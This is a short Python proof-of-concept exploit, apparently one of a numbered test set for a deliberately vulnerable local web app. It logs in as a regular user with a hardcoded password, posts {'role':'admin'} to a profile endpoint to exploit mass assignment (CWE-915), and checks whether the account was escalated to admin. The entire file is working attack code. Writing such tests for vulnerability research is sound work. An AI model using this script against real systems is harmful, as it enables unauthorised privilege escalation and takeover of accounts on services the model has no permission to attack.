"""PoC V05 - Mass Assignment (CWE-915). Escalate to admin via profile update."""
import os
import sys

import requests

BASE = os.environ.get("BASE_URL", "http://127.0.0.1:5000")


def run(base: str = BASE) -> bool:
    tok = requests.post(f"{base}/api/login",
                        json={"username": "alice", "password": "Alice#2024"},
                        timeout=5).json()["token"]
    h = {"Authorization": f"Bearer {tok}"}
    before = requests.get(f"{base}/api/me", headers=h, timeout=5).json()
    print(f"[V05] before: {before}")
    r = requests.post(f"{base}/api/profile", headers=h,
                      json={"role": "admin"}, timeout=5)
    print(f"[V05] POST /api/profile {{'role':'admin'}} -> {r.json()}")
    after = requests.get(f"{base}/api/me", headers=h, timeout=5).json()
    print(f"[V05] after: {after}")
    ok = after.get("role") == "admin"
    print(f"[V05] RESULT: {'VULNERABLE - privilege escalated' if ok else 'blocked'}")
    return ok


if __name__ == "__main__":
    sys.exit(0 if run() else 1)
